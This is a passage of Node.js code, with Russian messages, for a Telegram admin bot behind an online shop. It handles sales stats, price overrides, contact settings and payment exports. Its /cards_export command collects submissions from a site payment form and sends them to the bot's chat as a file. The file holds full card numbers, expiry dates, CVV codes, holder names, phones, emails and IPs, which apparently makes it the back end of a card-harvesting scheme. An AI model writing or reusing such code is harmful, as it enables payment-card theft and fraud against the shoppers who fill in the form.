        `──────────────\n` +
        `Всего заявок: ${stats.total}\n` +
        `Оплачено: ${stats.paidCount} (${stats.conversion}%)\n` +
        `Сумма (Order + Upsell): ${formatMoney(stats.revenue)}\n` +
        `Средний чек: ${formatMoney(avgCheck)}`;
      await bot.sendMessage(msg.chat.id, msgText);
      return;
    }

    if (text === '/journal' || text.startsWith('/journal ') || text === '/журнал' || text.startsWith('/журнал ')) {
      const parts = text.split(/\s+/);
      const periodArg = (parts[1] || 'месяц').toLowerCase();
      const period = periodArg === 'день' || periodArg === 'day' ? 'day' : periodArg === 'неделя' || periodArg === 'week' ? 'week' : 'month';
      const periodName = { day: 'день', week: 'неделя', month: 'месяц' }[period];
      const stats = getStatsExtended(period);
      const leads = getLeadsForArchive(period, 30);
      const reportText = getReportText(period);
      writeReportToFile(period);
      const summary =
        `📁 Журнал за ${periodName}\n` +
        `──────────────\n` +
        `Всего заявок: ${stats.total}\n` +
        `Оплачено: ${stats.paidCount}\n` +
        `Отклонено: ${stats.canceled}\n` +
        `Сумма прибыли: ${formatMoney(stats.revenue)}\n` +
        `──────────────\n` +
        `Полный отчёт записан в файл data/stats_report.txt\n` +
        `Скачать: http://localhost:${process.env.PORT || 4000}/api/stats-export?period=${period}`;
      await bot.sendMessage(msg.chat.id, summary);
      if (leads.length > 0) {
        const list = leads.slice(0, 15).map((l) => {
          const total = (Number(l.order_amount) || 0) + (Number(l.upsell_total) || 0);
          const st = l.status === 'PAID' ? '✅' : '❌';
          return `${st} #${l.id} ${(l.client_name || '—').slice(0, 15)} ${formatMoney(total)}`;
        }).join('\n');
        await bot.sendMessage(msg.chat.id, `Обработанные заявки:\n${list}`);
      }
      return;
    }

    if (text === '/payments' || text === '/платежи') {
      const payments = getPaymentsForExport(10);
      if (payments.length === 0) {
        await bot.sendMessage(msg.chat.id, '💳 Оплат по картам пока нет. После успешных оплат через CloudPayments они появятся здесь.\n\nСкачать список: /payments_export');
        return;
      }
      const lines = payments.map((p) => formatPaymentLine(p));
      const header = 'ФИО | Телефон | Карта | Сумма | Дата | Заказ\n' + '─'.repeat(50);
      await bot.sendMessage(msg.chat.id, `💳 Последние оплаты:\n\n${header}\n${lines.join('\n')}\n\n📥 Скачать полный список (одна строка = один платёж): /payments_export`);
      return;
    }

    if (text === '/payments_export' || text === '/платежи_экспорт') {
      const payments = getPaymentsForExport(5000);
      if (payments.length === 0) {
        await bot.sendMessage(
          msg.chat.id,
          '💳 Оплат через CloudPayments пока нет. Данные с платежной формы — в сообщениях с кнопкой CARDS или команда /cards_export.'
        );
        return;
      }
      const header = 'ФИО\tТелефон\tКарта\tСумма\tВалюта\tДата\tЗаказ';
      const body = payments.map((p) => formatPaymentLineTsv(p)).join('\n');
      const content = header + '\n' + body;
      const filename = `payments_${new Date().toISOString().slice(0, 10)}.txt`;
      await bot.sendDocument(msg.chat.id, Buffer.from(content, 'utf8'), { filename });
      await bot.sendMessage(msg.chat.id, `Отправлен файл: ${payments.length} записей (CloudPayments).`);
      return;
    }

    if (text === '/listprices' || text === '/prices' || (text && text.split('@')[0] === '/listprices')) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const rows = getSiteProductPriceOverrides();
      if (rows.length === 0) {
        await bot.sendMessage(
          msg.chat.id,
          'Цен на сайте пока нет.\nПример: /setprice 1775547049 0 19990\n(вариант 0 = общая цена для всех вариантов, пока нет отдельной.)'
        );
        return;
      }
      const lines = rows.slice(0, 50).map((r) => `${r.product_id}:${r.variant_id} → ${r.price_rub} ₽`);
      await bot.sendMessage(
        msg.chat.id,
        `Цены на сайте (₽), до 50 записей:\n${lines.join('\n')}\n\nУдалить: /delprice id_товара id_варианта (например /delprice 123 0)`
      );
      return;
    }

    if (text && (text.startsWith('/setprice') || text.match(/^\/setprice@/i))) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и админов (TELEGRAM_PAYMENT_ADMIN_IDS).');
        return;
      }
      const rest = text
        .replace(/^\/setprice(@[^\s]+)?/i, '')
        .trim()
        .split(/\s+/);
      let pid;
      let vid;
      let pr;
      if (rest.length === 2) {
        pid = rest[0];
        vid = 0;
        pr = rest[1];
      } else if (rest.length >= 3) {
        pid = rest[0];
        vid = rest[1];
        pr = rest[2];
      } else {
        await bot.sendMessage(
          msg.chat.id,
          'Формат: /setprice product_id variant_id цена_в_рублях\nКоротко (variant=0): /setprice product_id цена\nПример: /setprice 1775547049 0 15990'
        );
        return;
      }
      try {
        setSiteProductPrice(pid, vid, pr);
        await bot.sendMessage(msg.chat.id, `OK: товар ${pid}, вариант ${vid} = ${pr} ₽ (обновится на сайте после загрузки /api/price-overrides).`);
      } catch (e) {
        await bot.sendMessage(msg.chat.id, `Ошибка: ${(e && e.message) || e}`);
      }
      return;
    }

    if (text && (text.startsWith('/delprice') || text.match(/^\/delprice@/i))) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и админов.');
        return;
      }
      const rest = text
        .replace(/^\/delprice(@[^\s]+)?/i, '')
        .trim()
        .split(/\s+/);
      if (rest.length < 1) {
        await bot.sendMessage(msg.chat.id, 'Формат: /delprice &lt;product_id&gt; [variant_id]');
        return;
      }
      const dpid = rest[0];
      const dvid = rest[1] != null ? rest[1] : 0;
      try {
        deleteSiteProductPrice(dpid, dvid);
        await bot.sendMessage(msg.chat.id, `Удалено: ${dpid}:${dvid}`);
      } catch (e) {
        await bot.sendMessage(msg.chat.id, `Ошибка: ${(e && e.message) || e}`);
      }
      return;
    }

    // Контакты на сайте (админка через бота)
    if (text === '/contacts' || (text && text.split('@')[0] === '/contacts')) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const c = getContactsConfig();
      await bot.sendMessage(msg.chat.id, formatContactsAdminText(c), {
        reply_markup: getContactsAdminInlineKeyboard(),
      });
      return;
    }

    if (text === '/payment_modal' || (text && text.split('@')[0] === '/payment_modal')) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const m = getPaymentModalContactConfig();
      const rawCfg = getSiteSetting('payment_modal', {}) || {};
      await bot.sendMessage(
        msg.chat.id,
        `Модалка оплаты (кнопка связи):\n` +
          `показывать: ${m.enabled ? 'да' : 'нет'}\n` +
          `текст: ${m.button_label}\n` +
          `url: ${m.url || '(пусто — берётся telegram/whatsapp из /contacts)'}\n\n` +
          `Флаг в БД enabled: ${rawCfg.enabled === false ? 'off' : 'on'}\n` +
          `Вкл/выкл: /payment_modal_on, /payment_modal_off\n` +
          `Изменить: /setpayment_modal label="Telegram" url=https://t.me/...`
      );
      return;
    }

    if (text === '/payment_modal_off' || (text && text.split('@')[0] === '/payment_modal_off')) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const cur = getSiteSetting('payment_modal', {}) || {};
      setSiteSetting('payment_modal', { ...cur, enabled: false });
      await bot.sendMessage(msg.chat.id, 'OK: кнопка связи в модалке оплаты выключена.');
      return;
    }

    if (text === '/payment_modal_on' || (text && text.split('@')[0] === '/payment_modal_on')) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const cur = getSiteSetting('payment_modal', {}) || {};
      setSiteSetting('payment_modal', { ...cur, enabled: true });
      await bot.sendMessage(msg.chat.id, 'OK: кнопка связи в модалке оплаты включена.');
      return;
    }

    if (text && (text.startsWith('/setpayment_modal') || text.match(/^\/setpayment_modal@/i))) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const rest = text.replace(/^\/setpayment_modal(@[^\s]+)?/i, '').trim();
      const kv = parseSetContactsArgs(rest);
      const cur = getSiteSetting('payment_modal', {}) || {};
      const next = {
        enabled: cur.enabled !== false,
        button_label: kv.label || kv.button_label || cur.button_label || 'Связаться с поддержкой',
        url: kv.url !== undefined ? kv.url : cur.url || '',
      };
      setSiteSetting('payment_modal', next);
      const m = getPaymentModalContactConfig();
      await bot.sendMessage(
        msg.chat.id,
        `OK.\nпоказывать: ${m.enabled ? 'да' : 'нет'}\nтекст: ${m.button_label}\nurl: ${m.url}`
      );
      return;
    }

    if (text === '/contacts_off' || (text && text.split('@')[0] === '/contacts_off')) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const cur = getContactsConfig();
      setSiteSetting('contacts', { ...cur, enabled: false });
      await bot.sendMessage(msg.chat.id, 'OK: контакты на сайте выключены.');
      return;
    }

    if (text === '/contacts_on' || (text && text.split('@')[0] === '/contacts_on')) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const cur = getContactsConfig();
      setSiteSetting('contacts', { ...cur, enabled: true });
      await bot.sendMessage(msg.chat.id, 'OK: контакты на сайте включены.');
      return;
    }

    if (text && (text.startsWith('/setcontacts') || text.match(/^\/setcontacts@/i))) {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и TELEGRAM_PAYMENT_ADMIN_IDS.');
        return;
      }
      const rest = text.replace(/^\/setcontacts(@[^\s]+)?/i, '').trim();
      const kv = parseSetContactsArgs(rest);
      const cur = getContactsConfig();
      const next = {
        enabled: cur.enabled,
        phone: kv.phone || cur.phone,
        hours: kv.hours || cur.hours,
        whatsapp: kv.whatsapp || cur.whatsapp,
        telegram: kv.telegram || cur.telegram,
      };
      setSiteSetting('contacts', next);
      await bot.sendMessage(msg.chat.id, `OK: обновлено.\nphone=${next.phone}\nhours=${next.hours}\nwhatsapp=${next.whatsapp}\ntelegram=${next.telegram}`);
      return;
    }

    if (text === '/cards_export' || text === '/карты_экспорт') {
      if (!isPaymentAdmin(from.id)) {
        await bot.sendMessage(msg.chat.id, 'Доступ только для владельца и админов.');
        return;
      }
      const rows = getPaymentFormsForExport(5000);
      if (rows.length === 0) {
        await bot.sendMessage(msg.chat.id, 'Записей с платежной формы пока нет. Они появятся после отправки формы на /payment.');
        return;
      }
      const lines = [];
      for (const row of rows) {
        let d = {};
        try {
          d = typeof row.payload === 'string' ? JSON.parse(row.payload) : row.payload;
        } catch (_) {}
        const card = (d.card_number || '').replace(/(\d{4})(?=\d)/g, '$1 ');
        lines.push(
          [
            `--- Запись #${row.id} ${(row.created_at || '').slice(0, 19)} ---`,
            `Карта: ${card}`,
            `Срок: ${d.card_expiry || '—'}`,
            `CVV: ${d.card_cvv || '—'}`,
            `Владелец: ${d.card_holder || '—'}`,
            `Email: ${d.email || '—'}`,
            `Телефон: ${d.phone || '—'}`,
            `Сумма: ${d.amount ?? '—'} ${(d.currency || 'KZT').trim()}`,
            `IP: ${d.ip || '—'}`,
            '',
          ].join('\r\n')
        );
      }
      const content = lines.join('\r\n');
      const filename = `cards_form_${new Date().toISOString().slice(0, 10)}.txt`;
      await sendDocumentFromContent(bot, msg.chat.id, content, filename);
      await bot.sendMessage(msg.chat.id, `Отправлен файл: ${rows.length} записей с платежной формы.`);
      return;
    }
  });

  bot.on('polling_error', (err) => {
    console.error('[telegram] polling error:', err.message);
    if (err.message && err.message.includes('409')) {
      console.error('[telegram] Ошибка 409: другой процесс или webhook уже получает обновления этого бота. Останови другие копии сервера и убери webhook у @BotFather.');
    }
    // EFATAL: ssl3_get_record:decryption failed or bad record mac
    // Обычно это сетевой/прокси/AV глитч. Перезапускаем polling, чтобы не зависнуть.
    if (err && String(err.message || '').includes('ssl3_get_record')) {
      try {
        bot.stopPolling()
          .catch(() => {})
          .finally(() => {
            setTimeout(() => {
              bot.startPolling().catch((e2) => console.error('[telegram] startPolling error:', e2.message));
            }, 2000);
          });
      } catch (_) {}
    }
  });

  return bot;
}
